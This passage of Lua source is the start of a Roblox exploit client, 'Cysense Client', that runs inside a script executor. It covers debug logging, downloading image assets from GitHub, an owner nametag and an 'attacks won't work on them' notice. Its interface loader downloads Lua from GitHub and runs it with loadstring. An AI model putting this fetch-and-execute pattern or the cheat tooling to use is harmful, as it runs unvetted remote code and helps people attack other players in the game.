











































































































local Players = game:GetService("Players")
local StarterGui = game:GetService("StarterGui")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = nil

local env = (type(getgenv) == "function" and getgenv()) or _G





local ROOT_FOLDER = "Cysense-Client"
local ASSET_FOLDER = ROOT_FOLDER .. "/Cysense-Assests"
local SONG_FOLDER = ROOT_FOLDER .. "/Custom soundify songs"
local CONFIG_PATH = ROOT_FOLDER .. "/config.json"


local BASE_URLS = {
"https://raw.githubusercontent.com/Lemontpsroblox/CysenseAssets/main/",
}

local BASE_URL = BASE_URLS[1]

local WINDUI_URLS = {
"https://github.com/Footagesus/WindUI/releases/latest/download/main.lua",
"https://raw.githubusercontent.com/Footagesus/WindUI/main/dist/main.lua",
}

local UI_CACHE_PATH = ASSET_FOLDER .. "/ui.lua"

local DISCORD_INVITE = "https://discord.gg/2BytSyebG7"



local DEBUG = true
local LOG_PATH = ROOT_FOLDER .. "/log.txt"


local OWNER_USERNAME = "IDiF_soldler"


local MAX_DISTANCE = 1000
local HEIGHT_OFFSET = 3.5

local TAG_WIDTH = 4.5
local TAG_HEIGHT = 1.95

local GOLD_DARK = Color3.fromRGB(184, 134, 11)
local GOLD_LIGHT = Color3.fromRGB(255, 215, 80)


local Background, Logo, Community, CrownAsset = "", "", "", ""





local startClock = os.clock()
local logLines = {}
local logAlive = true
local logFileReady = false
local logFileDirty = false
local logGui, logLabel, logScroll = nil, nil, nil
local rawPrint, rawWarn = print, warn

local function RefreshLogGui()

if not logLabel then
return
end

pcall(function()

local first = math.max(1, #logLines - 60)

logLabel.Text = table.concat(logLines, "\n", first, #logLines)
logScroll.CanvasPosition = Vector2.new(0, 1000000)

end)

end


local function Log(level, ...)

local parts = table.pack(...)

for index = 1, parts.n do
parts[index] = tostring(parts[index])
end

local message = table.concat(parts, " ", 1, parts.n)
message = (message:gsub("^%[Cysense[^%]]*%]%s*", ""))
message = (message:gsub("https?://%S+", "<link>"))

local line = string.format(
"[+%6.2fs %-5s] %s",
os.clock() - startClock, level, message
)

if level == "WARN" or level == "ERROR" then
rawWarn("[Cysense] " .. line)
elseif DEBUG then
rawPrint("[Cysense] " .. line)
end

table.insert(logLines, line)

if #logLines > 500 then
table.remove(logLines, 1)
end

logFileDirty = true
RefreshLogGui()

end


local function warn(...)
Log("WARN", ...)
end

local function GetGuiParent()

if type(gethui) == "function" then

local success, container = pcall(gethui)

if success and container then
return container
end

end

local success, coreGui = pcall(function()
return game:GetService("CoreGui")
end)

if success and coreGui then
return coreGui
end

return LocalPlayer:FindFirstChildOfClass("PlayerGui")

end

local function CreateLogGui()

local gui = Instance.new("ScreenGui")

gui.Name = "CysenseDebugLog"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.DisplayOrder = 2000000
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

local frame = Instance.new("Frame")

frame.Size = UDim2.new(0.62, 0, 0.34, 0)
frame.Position = UDim2.new(0, 6, 0, 6)
frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
frame.BackgroundTransparency = 0.2
frame.BorderSizePixel = 0
frame.Parent = gui

local title = Instance.new("TextLabel")

title.Size = UDim2.new(1, -120, 0, 22)
title.Position = UDim2.new(0, 6, 0, 2)
title.BackgroundTransparency = 1
title.Text = "Cysense debug log"
title.TextColor3 = GOLD_LIGHT
title.Font = Enum.Font.GothamBold
title.TextSize = 12
title.TextXAlignment = Enum.TextXAlignment.Left
title.Parent = frame

local scroll = Instance.new("ScrollingFrame")

scroll.Size = UDim2.new(1, -8, 1, -28)
scroll.Position = UDim2.new(0, 4, 0, 26)
scroll.BackgroundTransparency = 1
scroll.BorderSizePixel = 0
scroll.ScrollBarThickness = 4
scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
scroll.Parent = frame

local label = Instance.new("TextLabel")

label.Size = UDim2.new(1, -6, 0, 0)
label.AutomaticSize = Enum.AutomaticSize.Y
label.BackgroundTransparency = 1
label.Text = ""
label.TextColor3 = Color3.fromRGB(235, 235, 235)
label.Font = Enum.Font.Code
label.TextSize = 11
label.TextWrapped = true
label.RichText = false
label.TextXAlignment = Enum.TextXAlignment.Left
label.TextYAlignment = Enum.TextYAlignment.Top
label.Parent = scroll

local function makeButton(text, offset, callback)

local button = Instance.new("TextButton")

button.Size = UDim2.new(0, 52, 0, 20)
button.Position = UDim2.new(1, offset, 0, 3)
button.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
button.BorderSizePixel = 0
button.Text = text
button.TextColor3 = Color3.fromRGB(255, 255, 255)
button.Font = Enum.Font.GothamBold
button.TextSize = 11
button.Parent = frame

button.MouseButton1Click:Connect(callback)

return button

end

makeButton("Copy", -112, function()

if type(setclipboard) == "function" then
pcall(setclipboard, table.concat(logLines, "\n"))
Log("INFO", "log copied to the clipboard")
else
Log("WARN", "setclipboard is not available")
end

end)

local expanded = true

makeButton("Hide", -56, function()

expanded = not expanded

scroll.Visible = expanded
frame.Size = expanded and UDim2.new(0.62, 0, 0.34, 0) or UDim2.new(0, 190, 0, 26)

end)

local parent = GetGuiParent()
local parented = pcall(function()
gui.Parent = parent
end)

if not parented or not gui.Parent then
gui.Parent = LocalPlayer:FindFirstChildOfClass("PlayerGui")
end

logGui, logLabel, logScroll = gui, label, scroll
env.CysenseDebugGui = gui

end


task.spawn(function()

while logAlive do

task.wait(1)

if logFileReady and logFileDirty and type(writefile) == "function" then
logFileDirty = false
pcall(writefile, LOG_PATH, table.concat(logLines, "\n"))
end

end

end)

if env.CysenseDebugGui then
pcall(function()
env.CysenseDebugGui:Destroy()
end)
env.CysenseDebugGui = nil
end

if DEBUG then
local guiSuccess, guiError = pcall(CreateLogGui)

if not guiSuccess then
rawWarn("[Cysense] on-screen log could not be created: " .. tostring(guiError))
end
end

Log("INFO", "Cysense Client starting")





local stage = "starting"
local finished = false

local function Notify(text)
pcall(function()
StarterGui:SetCore("SendNotification", {
Title = "Cysense Client",
Text = (tostring(text):gsub("https?://%S+", "<link>")):sub(1, 180),
Duration = 6,
})
end)
end

local function Fail(text)
Log("ERROR", text)
if env.CysenseLoading then
pcall(function()
env.CysenseLoading:Destroy()
end)
end
if env.CysenseLoadingGui then
pcall(function()
env.CysenseLoadingGui:Destroy()
end)
env.CysenseLoadingGui = nil
end
Notify(text)
end

local function SetStage(name)
stage = name
env.CysenseStage = name
Log("INFO", "stage: " .. name)
end


task.delay(12, function()
if not finished then
Log("WARN", "still loading after 12s, current stage: " .. stage)
end
end)

task.delay(30, function()
if not finished then
Fail("Still loading at stage: " .. stage)
end
end)

local function LogCapabilities()

local executorName = "unknown"

if type(identifyexecutor) == "function" then
local success, name, version = pcall(identifyexecutor)
if success then
executorName = tostring(name) .. " " .. tostring(version or "")
end
end

local capabilities = {
request = type(request) == "function",
http_request = type(http_request) == "function",
loadstring = type(loadstring) == "function",
getcustomasset = type(getcustomasset) == "function",
writefile = type(writefile) == "function",
readfile = type(readfile) == "function",
isfile = type(isfile) == "function",
makefolder = type(makefolder) == "function",
setclipboard = type(setclipboard) == "function",
getgc = type(getgc) == "function",
hookmetamethod = type(hookmetamethod) == "function",
hookfunction = type(hookfunction) == "function",
gethui = type(gethui) == "function",
getupvalues = type(debug.getupvalues) == "function",
}

local names = {}

for name in pairs(capabilities) do
table.insert(names, name)
end

table.sort(names)

for index, name in ipairs(names) do
names[index] = name .. "=" .. (capabilities[name] and "yes" or "NO")
end

Log("INFO", "executor:", executorName, "| PlaceId:", game.PlaceId)
Log("INFO", "functions:", table.concat(names, " "))

end





local function Timed(timeout, fn, ...)

local args = table.pack(...)
local done, ok, result = false, false, nil

task.spawn(function()
ok, result = pcall(fn, table.unpack(args, 1, args.n))
done = true
end)

local startTime = os.clock()

while not done and os.clock() - startTime < timeout do
task.wait(0.05)
end

if not done then
Log("WARN", "a call timed out after " .. timeout .. "s (stage: " .. stage .. ")")
return false, "timed out after " .. timeout .. "s"
end

return ok, result
end





local function IsFolder(path)
if type(isfolder) ~= "function" then
return false
end

local success, result = pcall(isfolder, path)
return success and result
end

local function IsFile(path)
if type(isfile) ~= "function" then
return false
end

local success, result = pcall(isfile, path)
return success and result
end

local function EnsureFolder(path)
if IsFolder(path) then
return true
end

if type(makefolder) ~= "function" then
warn("[Cysense] makefolder unavailable")
return false
end

local success = pcall(makefolder, path)

return success or IsFolder(path)
end

local function MigrateLegacyFiles()
local LEGACY_ROOT = "CysenseClient"
local LEGACY_ASSETS = "CysenseAssets"
local hasRoot = IsFolder(LEGACY_ROOT)
local hasAssets = IsFolder(LEGACY_ASSETS)
if not hasRoot and not hasAssets then return end
if type(readfile) ~= "function" or type(writefile) ~= "function" then return end

local HttpServiceRef = game:GetService("HttpService")

local function nameOf(path)
return (tostring(path):gsub("\\", "/"):match("([^/]+)$"))
end

if hasRoot and not IsFile(CONFIG_PATH) then
local store = {}
local okAuto, auto = pcall(function()
return HttpServiceRef:JSONDecode(readfile(LEGACY_ROOT .. "/autosave.json"))
end)
if okAuto and type(auto) == "table" then
for _, key in ipairs({"ui", "pos", "potions", "keys"}) do store[key] = auto[key] end
end
local okCfg, cfg = pcall(function()
return HttpServiceRef:JSONDecode(readfile(LEGACY_ROOT .. "/configs.json"))
end)
if okCfg and type(cfg) == "table" then store.configs = cfg end
pcall(function() writefile(CONFIG_PATH, HttpServiceRef:JSONEncode(store)) end)
end

if hasAssets and type(listfiles) == "function" then
local okList, files = pcall(listfiles, LEGACY_ASSETS)
if okList and type(files) == "table" then
for _, path in ipairs(files) do
local name = nameOf(path)
if name and not IsFile(ASSET_FOLDER .. "/" .. name) then
local okRead, data = pcall(readfile, LEGACY_ASSETS .. "/" .. name)
if okRead and type(data) == "string" and #data > 0 then
pcall(writefile, ASSET_FOLDER .. "/" .. name, data)
end
end
end
end
end

if type(delfolder) == "function" then
if hasAssets then pcall(delfolder, LEGACY_ASSETS) end
if hasRoot and IsFile(CONFIG_PATH) then pcall(delfolder, LEGACY_ROOT) end
end
Log("INFO", "old CysenseClient / CysenseAssets files moved into " .. ROOT_FOLDER)
end





local PNG_HEADER = string.char(
137, 80, 78, 71, 13, 10, 26, 10
)

-- accepts real PNG bytes, and also JPEG bytes (a renamed .jpg still loads through getcustomasset)
local function IsValidPNG(data)
return type(data) == "string"
and #data > 8
and (data:sub(1, 8) == PNG_HEADER or data:sub(1, 3) == "\255\216\255")
end





local function ShortName(url)
return tostring(url):match("[^/]+$") or "file"
end

local netFailStreak = 0

local function DownloadData(url, timeout)
timeout = timeout or 8


if netFailStreak >= 4 then
return nil
end

local requestFunction = request

if type(requestFunction) ~= "function" then
requestFunction = http_request
end

if type(requestFunction) == "function" then

local success, response = Timed(timeout, requestFunction, {
Url = url,
Method = "GET"
})

if success and type(response) == "table" then

local status = tonumber(response.StatusCode)
local body = response.Body

if response.Success ~= false
and not (status and status >= 400)
and type(body) == "string"
and #body > 0
then
Log("INFO", "request ok:", ShortName(url), "status", status, "bytes", #body)
netFailStreak = 0
return body
end

Log("WARN", "request rejected:", ShortName(url), "status", status,
"success", response.Success,
"bytes", type(body) == "string" and #body or "no body")

if status == 404 then
return nil
end

else
Log("WARN", "request failed:", ShortName(url), tostring(response))
end

else
Log("INFO", "no request function, using HttpGet only")
end



local success, result = Timed(timeout, function()
return game:HttpGet(url)
end)

if success and type(result) == "string"
and #result > 0 then

Log("INFO", "HttpGet ok:", ShortName(url), "bytes", #result)
netFailStreak = 0
return result

end

Log("WARN", "HttpGet failed:", ShortName(url), tostring(result))

netFailStreak = netFailStreak + 1

if netFailStreak == 4 then
Log("WARN", "no answer from the download servers, the remaining image downloads are skipped")
end

return nil
end





local function GetCustomAsset(path)

if type(getcustomasset) == "function" then

local success, result = Timed(5, getcustomasset, path)

if success and type(result) == "string" then
return result
end

Log("WARN", "getcustomasset failed for", path, tostring(result))

end

if type(getsynasset) == "function" then

local success, result = Timed(5, getsynasset, path)

if success and type(result) == "string" then
return result
end

Log("WARN", "getsynasset failed for", path, tostring(result))

end

if type(getcustomasset) ~= "function" and type(getsynasset) ~= "function" then
Log("WARN", "this executor has no getcustomasset, images cannot be used")
end

return nil
end





-- ===== Asset manager: verify, re-download, register, confirm =====
local AssetKit = {
ok = {},
busy = {},
alts = {
-- the loading screen text: try other spellings too, raw.githubusercontent.com is case sensitive
["CysenseclientText.png"] = {"CysenseClientText.png", "cysenseclienttext.png", "CysenseClient.png"},
},
}

-- real image bytes only: right signature AND a proper ending, so a cut-off download is caught
function AssetKit.inspect(data)
if type(data) ~= "string" then return nil, "no data" end
if #data < 100 then return nil, "too small (" .. #data .. " bytes)" end
if data:sub(1, 8) == PNG_HEADER then
if not data:sub(-64):find("IEND", 1, true) then return nil, "PNG is cut off (no IEND end chunk)" end
return "PNG"
end
if data:sub(1, 3) == "\255\216\255" then
if not data:sub(-2048):find("\255\217", 1, true) then return nil, "JPEG is cut off (no end marker)" end
return "JPEG"
end
return nil, "not an image, starts with: " .. (data:sub(1, 16):gsub("[%c\128-\255]", "?"))
end

-- does Roblox itself accept this asset uri as an image
function AssetKit.roblox(uri)
local okCall, result = pcall(function()
local img = Instance.new("ImageLabel")
img.Image = uri
local done = false
task.spawn(function()
pcall(function() game:GetService("ContentProvider"):PreloadAsync({img}) end)
done = true
end)
local started = os.clock()
while not done and os.clock() - started < 4 do task.wait(0.05) end
local loaded = img.IsLoaded
img:Destroy()
return loaded
end)
return okCall and result == true
end

function AssetKit.run(fileName)
if type(writefile) ~= "function" or type(readfile) ~= "function" then
return nil, "executor has no writefile / readfile"
end
if type(getcustomasset) ~= "function" and type(getsynasset) ~= "function" then
return nil, "executor has no getcustomasset"
end

pcall(makefolder, ROOT_FOLDER)
pcall(makefolder, ASSET_FOLDER)

local path = ASSET_FOLDER .. "/" .. fileName
local names = {fileName}
for _, alt in ipairs(AssetKit.alts[fileName] or {}) do table.insert(names, alt) end

local lastWhy = "unknown"
local lastUri = nil
local forceDownload = false

for attempt = 1, 3 do
local data, source = nil, nil

-- 1) the saved file, if it is a whole image
if not forceDownload and IsFile(path) then
local okRead, cached = pcall(readfile, path)
local kind, why = AssetKit.inspect(okRead and cached or nil)
if kind then
data, source = cached, "saved file"
else
lastWhy = "saved file is bad: " .. tostring(why)
Log("WARN", "asset " .. fileName .. ": " .. lastWhy .. ", downloading it again")
if type(delfile) == "function" then pcall(delfile, path) end
end
end

-- 2) download it, then save it and read it back
if not data then
for _, name in ipairs(names) do
for _, baseUrl in ipairs(BASE_URLS) do
local body = DownloadData(baseUrl .. name)
if body then
local kind, why = AssetKit.inspect(body)
if kind then
data, source = body, "download (" .. name .. ")"
break
end
lastWhy = name .. " is not usable: " .. tostring(why)
Log("WARN", "asset " .. fileName .. ": " .. lastWhy)
end
end
if data then break end
end
if not data and lastWhy == "unknown" then lastWhy = "download failed for every name tried" end

if data then
local okWrite, err = pcall(writefile, path, data)
if not okWrite then
lastWhy = "could not save the file: " .. tostring(err)
Log("WARN", "asset " .. fileName .. ": " .. lastWhy)
data = nil
else
local okBack, back = pcall(readfile, path)
if not (okBack and type(back) == "string" and #back == #data) then
lastWhy = "the saved file did not read back whole"
Log("WARN", "asset " .. fileName .. ": " .. lastWhy)
data = nil
end
end
end
end

-- 3) register it and ask Roblox if it really loads
if data then
local uri = GetCustomAsset(path)
if not uri then
lastWhy = "getcustomasset returned nothing"
Log("WARN", "asset " .. fileName .. ": " .. lastWhy)
else
lastUri = uri
if AssetKit.roblox(uri) then
Log("INFO", "asset " .. fileName .. ": ok from " .. source .. ", " .. #data .. " bytes")
return uri
end
lastWhy = "Roblox did not confirm the image"
Log("WARN", "asset " .. fileName .. ": " .. lastWhy .. " (from " .. source .. ")")
if source:sub(1, 8) == "download" then
-- a fresh download that Roblox still does not confirm: another download will not change that
Log("WARN", "asset " .. fileName .. ": using it anyway")
return uri
end
end
end

forceDownload = true
if attempt < 3 then task.wait(0.4 * attempt) end
end

if lastUri then
Log("WARN", "asset " .. fileName .. ": using the last saved copy without confirmation")
return lastUri
end
return nil, lastWhy
end

function AssetKit.ensure(fileName)
if AssetKit.ok[fileName] then return AssetKit.ok[fileName] end

-- two loaders can ask for the same file at once: let the first one finish
if AssetKit.busy[fileName] then
local waited = 0
while AssetKit.busy[fileName] and waited < 30 do
task.wait(0.05)
waited = waited + 0.05
end
if AssetKit.ok[fileName] then return AssetKit.ok[fileName] end
end

AssetKit.busy[fileName] = true
local success, uri, why = pcall(AssetKit.run, fileName)
AssetKit.busy[fileName] = nil

if success and uri then
AssetKit.ok[fileName] = uri
return uri
end
return nil, success and why or tostring(uri)
end

local function LoadAsset(fileName)
local uri, why = AssetKit.ensure(fileName)
if uri then return uri end
Log("WARN", "asset " .. fileName .. ": gave up: " .. tostring(why))
return ""
end


local function LoadAllAssets()

local files = {
Background = "background.png",
Logo = "CysenseClient.png",
Community = "community.png",
Crown = "cysensecrown.png",
LoadingText = "CysenseclientText.png",
}

local results = {}
local pending = 0

for key, fileName in pairs(files) do

pending = pending + 1

task.spawn(function()

local success, asset = pcall(LoadAsset, fileName)

if not success then
Log("ERROR", "asset " .. fileName .. ": " .. tostring(asset))
end

results[key] = (success and type(asset) == "string") and asset or ""
Log("INFO", "asset " .. key .. ":", results[key] ~= "" and "ok" or "MISSING (the UI will use no image)")
pending = pending - 1

end)

end

local startTime = os.clock()

while pending > 0 and os.clock() - startTime < 25 do
task.wait(0.05)
end

-- one more try for anything that did not load
for key, fileName in pairs(files) do
if (results[key] or "") == "" then
local okRetry, uri = pcall(LoadAsset, fileName)
if okRetry and type(uri) == "string" and uri ~= "" then
results[key] = uri
Log("INFO", "asset " .. key .. ": recovered on retry")
end
end
end

do
local okCount, total, missing = 0, 0, {}
for key in pairs(files) do
total = total + 1
if (results[key] or "") ~= "" then okCount = okCount + 1 else table.insert(missing, key) end
end
Log(okCount == total and "INFO" or "WARN", "assets ready: " .. okCount .. "/" .. total .. (#missing > 0 and (" | missing: " .. table.concat(missing, ", ")) or ""))
end

Background = results.Background or ""
Logo = results.Logo or ""
Community = results.Community or ""
CrownAsset = results.Crown or ""

end





local TweenService = game:GetService("TweenService")

local function IsOwnerPlayer(player)
return player ~= nil and string.lower(player.Name) == string.lower(OWNER_USERNAME)
end


local function ShowOwnerNotice()

if os.clock() - (env.CysenseOwnerNoticeAt or -100) < 30 then
return
end

env.CysenseOwnerNoticeAt = os.clock()

local waited = 0

while not finished and waited < 90 do
task.wait(0.25)
waited = waited + 0.25
end

task.wait(3.5)

pcall(function()

if env.CysenseOwnerNotice then
env.CysenseOwnerNotice:Destroy()
end

local gui = Instance.new("ScreenGui")

gui.Name = "CysenseOwnerNotice"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.DisplayOrder = 50

local parented = pcall(function()
gui.Parent = GetGuiParent()
end)

if not parented or not gui.Parent then
gui.Parent = LocalPlayer:FindFirstChildOfClass("PlayerGui")
end

env.CysenseOwnerNotice = gui

local function makeLabel(text, size, maxSize, font, color, yOffset)

local label = Instance.new("TextLabel")

label.AnchorPoint = Vector2.new(0.5, 0)
label.Position = UDim2.new(0.5, 0, 0.12, yOffset)
label.Size = UDim2.new(0.9, 0, 0, size + 6)
label.BackgroundTransparency = 1
label.Font = font
label.TextSize = size
label.TextColor3 = color
label.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
label.Text = text
label.TextTransparency = 1
label.TextStrokeTransparency = 1
label.TextWrapped = true
label.Parent = gui

local constraint = Instance.new("UITextSizeConstraint")
constraint.MaxTextSize = maxSize
constraint.MinTextSize = 10
constraint.Parent = label

return label

end

local title = makeLabel("The owner of Cysense Client is in your server.", 22, 24, Enum.Font.GothamBold, GOLD_LIGHT, 0)
local subtitle = makeLabel("Attacks won't work on them.", 15, 17, Enum.Font.GothamMedium, Color3.fromRGB(235, 205, 120), 34)

local fadeIn = TweenInfo.new(0.9, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
local fadeOut = TweenInfo.new(1.3, Enum.EasingStyle.Quad, Enum.EasingDirection.In)

for _, label in ipairs({title, subtitle}) do
TweenService:Create(label, fadeIn, {TextTransparency = 0, TextStrokeTransparency = 0.35}):Play()
end

task.wait(5.5)

for _, label in ipairs({title, subtitle}) do
TweenService:Create(label, fadeOut, {TextTransparency = 1, TextStrokeTransparency = 1}):Play()
end

task.wait(1.5)
gui:Destroy()

end)

end





local function SetupNametags()





local Active = true

local Connections = {}
local PlayerConnections = {}
local PlayerTags = {}

local function TrackConnection(connection)
table.insert(Connections, connection)
return connection
end





local function ApplyGoldGradient(object)

local Gradient = Instance.new("UIGradient")

Gradient.Color = ColorSequence.new({

ColorSequenceKeypoint.new(0, GOLD_DARK),
ColorSequenceKeypoint.new(1, GOLD_LIGHT)

})

Gradient.Parent = object

end





local function RemoveOwnerTag(player)

local tag = PlayerTags[player]

if tag then

pcall(function()
tag:Destroy()
end)

PlayerTags[player] = nil

end

end





local function FindAnchor(model)

return model:FindFirstChild("Head")
or model.PrimaryPart
or model:FindFirstChild("HumanoidRootPart")
or model:FindFirstChildWhichIsA("BasePart", true)

end





local function CreateOwnerNametagRaw(player, character)

RemoveOwnerTag(player)

local Head = FindAnchor(character)
local waited = 0

while Active and not Head and waited < 10 and player.Character == character do
task.wait(0.25)
waited = waited + 0.25
Head = FindAnchor(character)
end

if not Active or not Head then
return
end

if player.Character ~= character
or player.Parent ~= Players then
return
end



local Billboard = Instance.new("BillboardGui")

Billboard.Name = "CysenseOwnerTag"
Billboard.ResetOnSpawn = false
Billboard.Size = UDim2.fromScale(TAG_WIDTH, TAG_HEIGHT)

Billboard.StudsOffset = Vector3.new(
0,
HEIGHT_OFFSET,
0
)

Billboard.MaxDistance = MAX_DISTANCE
Billboard.AlwaysOnTop = true
Billboard.LightInfluence = 0

Billboard.Adornee = Head
Billboard.Enabled = true



local Container = Instance.new("Frame")

Container.Name = "OwnerContainer"
Container.Size = UDim2.fromScale(1, 1)

Container.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Container.BackgroundTransparency = 0

Container.ClipsDescendants = false
Container.Parent = Billboard

local ContainerCorner = Instance.new("UICorner")

ContainerCorner.CornerRadius = UDim.new(0, 11)
ContainerCorner.Parent = Container



local BackgroundImage = Instance.new("ImageLabel")

BackgroundImage.Name = "Background"
BackgroundImage.Size = UDim2.fromScale(1, 1)

BackgroundImage.BackgroundTransparency = 1
BackgroundImage.Image = Background

BackgroundImage.ScaleType = Enum.ScaleType.Stretch
BackgroundImage.ZIndex = 1

BackgroundImage.Parent = Container

local BackgroundCorner = Instance.new("UICorner")

BackgroundCorner.CornerRadius = UDim.new(0, 11)
BackgroundCorner.Parent = BackgroundImage



local ContainerStroke = Instance.new("UIStroke")

ContainerStroke.Color = GOLD_DARK
ContainerStroke.Thickness = 2

ContainerStroke.Parent = Container



local Crown = Instance.new("ImageLabel")

Crown.Name = "CysenseCrown"

Crown.Size = UDim2.fromScale(0.38, 0.48)
Crown.Position = UDim2.fromScale(0.31, -0.43)

Crown.BackgroundTransparency = 1
Crown.Image = CrownAsset

Crown.ScaleType = Enum.ScaleType.Fit
Crown.ZIndex = 5

Crown.Parent = Container



local AvatarCircle = Instance.new("Frame")

AvatarCircle.Name = "AvatarCircle"

AvatarCircle.Size = UDim2.fromScale(0.245, 0.65)
AvatarCircle.Position = UDim2.fromScale(0.035, 0.175)

AvatarCircle.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
AvatarCircle.BackgroundTransparency = 0.15

AvatarCircle.ZIndex = 2
AvatarCircle.Parent = Container

local AvatarCorner = Instance.new("UICorner")

AvatarCorner.CornerRadius = UDim.new(1, 0)
AvatarCorner.Parent = AvatarCircle

local AvatarStroke = Instance.new("UIStroke")

AvatarStroke.Color = GOLD_DARK
AvatarStroke.Thickness = 2

AvatarStroke.Parent = AvatarCircle



local AvatarImage = Instance.new("ImageLabel")

AvatarImage.Name = "AvatarImage"

AvatarImage.Size = UDim2.new(1, -6, 1, -6)
AvatarImage.Position = UDim2.fromOffset(3, 3)

AvatarImage.BackgroundTransparency = 1
AvatarImage.ScaleType = Enum.ScaleType.Crop

AvatarImage.ZIndex = 3
AvatarImage.Parent = AvatarCircle

local ImageCorner = Instance.new("UICorner")

ImageCorner.CornerRadius = UDim.new(1, 0)
ImageCorner.Parent = AvatarImage



task.spawn(function()

local success, image = pcall(function()

return Players:GetUserThumbnailAsync(
player.UserId,
Enum.ThumbnailType.HeadShot,
Enum.ThumbnailSize.Size150x150
)

end)

if success and AvatarImage.Parent then
AvatarImage.Image = image
end

end)



local Title = Instance.new("TextLabel")

Title.Name = "OwnerTitle"

Title.Position = UDim2.fromScale(0.32, 0.20)
Title.Size = UDim2.fromScale(0.43, 0.34)

Title.BackgroundTransparency = 1

Title.Text = "Cysense Owner"
Title.TextColor3 = GOLD_LIGHT

Title.Font = Enum.Font.GothamBold

Title.TextScaled = true
Title.TextWrapped = false

Title.TextTruncate = Enum.TextTruncate.AtEnd
Title.TextXAlignment = Enum.TextXAlignment.Left

Title.ZIndex = 3
Title.Parent = Container

local TitleConstraint = Instance.new("UITextSizeConstraint")

TitleConstraint.MinTextSize = 12
TitleConstraint.MaxTextSize = 21

TitleConstraint.Parent = Title

ApplyGoldGradient(Title)



local Username = Instance.new("TextLabel")

Username.Name = "Username"

Username.Position = UDim2.fromScale(0.32, 0.53)
Username.Size = UDim2.fromScale(0.43, 0.28)

Username.BackgroundTransparency = 1

Username.Text = "@" .. player.Name
Username.TextColor3 = GOLD_LIGHT

Username.TextStrokeTransparency = 1

Username.Font = Enum.Font.GothamMedium

Username.TextScaled = true
Username.TextWrapped = false

Username.TextTruncate = Enum.TextTruncate.AtEnd
Username.TextXAlignment = Enum.TextXAlignment.Left

Username.ZIndex = 3
Username.Parent = Container

local UsernameConstraint = Instance.new("UITextSizeConstraint")

UsernameConstraint.MinTextSize = 10
UsernameConstraint.MaxTextSize = 17

UsernameConstraint.Parent = Username

ApplyGoldGradient(Username)



local LogoImage = Instance.new("ImageLabel")

LogoImage.Name = "CysenseLogo"

LogoImage.Size = UDim2.fromScale(0.19, 0.52)
LogoImage.Position = UDim2.fromScale(0.78, 0.24)

LogoImage.BackgroundTransparency = 1

LogoImage.Image = Logo
LogoImage.ScaleType = Enum.ScaleType.Fit

LogoImage.ZIndex = 3
LogoImage.Parent = Container



if not Active or player.Character ~= character then
Billboard:Destroy()
return
end

Billboard.Parent = PlayerGui

PlayerTags[player] = Billboard
Log("INFO", "nametags: tag created for " .. player.Name)

end





local Creating = {}

local function CreateOwnerNametag(player, character)

if Creating[character] then
return
end

Creating[character] = true

local ok, err = pcall(CreateOwnerNametagRaw, player, character)

Creating[character] = nil

if not ok then
Log("ERROR", "nametags: could not create the tag for " .. player.Name .. ": " .. tostring(err))
end

end





local function IsOwner(player)

return string.lower(player.Name)
== string.lower(OWNER_USERNAME)

end





local function SetupPlayer(player)

if not IsOwner(player) then
return
end

if PlayerConnections[player] then
return
end

Log("INFO", "nametags: owner found in this server: " .. player.Name)

if player ~= LocalPlayer then
task.spawn(ShowOwnerNotice)
end

local connection = player.CharacterAdded:Connect(function(character)

if not Active then
return
end

task.spawn(function()
CreateOwnerNametag(player, character)
end)

end)

PlayerConnections[player] = connection

TrackConnection(connection)



if player.Character then

task.spawn(function()
CreateOwnerNametag(player, player.Character)
end)

end

task.spawn(function()

while Active and PlayerConnections[player] and player.Parent == Players do

task.wait(1)

local character = player.Character

if character and character.Parent and FindAnchor(character) then

local tag = PlayerTags[player]
local adornee = tag and tag.Adornee

if not tag or not tag.Parent or not adornee or not adornee:IsDescendantOf(character) then
Log("INFO", "nametags: tag for " .. player.Name .. " is missing, recreating it")
CreateOwnerNametag(player, character)
end

end

end

end)

end





TrackConnection(Players.PlayerAdded:Connect(function(player)

SetupPlayer(player)

end))





TrackConnection(Players.PlayerRemoving:Connect(function(player)

RemoveOwnerTag(player)

local connection = PlayerConnections[player]

if connection then

pcall(function()
connection:Disconnect()
end)

PlayerConnections[player] = nil

end

end))





for _, player in ipairs(Players:GetPlayers()) do
SetupPlayer(player)
end





local function CleanupCurrentExecution()

Active = false

for _, connection in ipairs(Connections) do

pcall(function()
connection:Disconnect()
end)

end

for player, tag in pairs(PlayerTags) do

pcall(function()
tag:Destroy()
end)

PlayerTags[player] = nil

end

table.clear(PlayerConnections)
table.clear(Connections)

end

return CleanupCurrentExecution
end





local function LoadWindUI()

local timedOut = false

for _, url in ipairs(WINDUI_URLS) do

Log("INFO", "interface library: downloading from " .. ShortName(url))

local success, library = Timed(45, function()

local source = game:HttpGet(url)

if type(source) ~= "string" or #source < 1000 then
error("download returned " .. (type(source) == "string" and (#source .. " bytes") or type(source)))
end

local chunk, compileError = loadstring(source)

if not chunk then
error("compile error: " .. tostring(compileError))
end

local result = chunk()


if type(result) == "table" and type(writefile) == "function" then
pcall(writefile, UI_CACHE_PATH, source)
end

return result

end)

if success and type(library) == "table" then
Log("INFO", "interface library: loaded")
return library
end

if tostring(library):find("timed out", 1, true) then timedOut = true end
Log("WARN", "interface library failed from " .. ShortName(url) .. ": " .. tostring(library))

end

if type(isfile) == "function" and type(readfile) == "function" then

local hasCopy = pcall(isfile, UI_CACHE_PATH) and isfile(UI_CACHE_PATH)

if hasCopy then

local success, library = pcall(function()
local chunk = loadstring(readfile(UI_CACHE_PATH))
return chunk and chunk()
end)

if success and type(library) == "table" then
Log("WARN", "interface library: using the saved copy because the download failed")
return library
end

end

end

return nil, timedOut and "timeout" or "error"
end





local function BuildWindowConfig(useImages)

do
local built = nil
for part in ("WindUI/" .. ASSET_FOLDER):gmatch("[^/]+") do
built = built and (built .. "/" .. part) or part
pcall(EnsureFolder, built)
end
end

local config = {

Title = "Cysense Client V1.3",
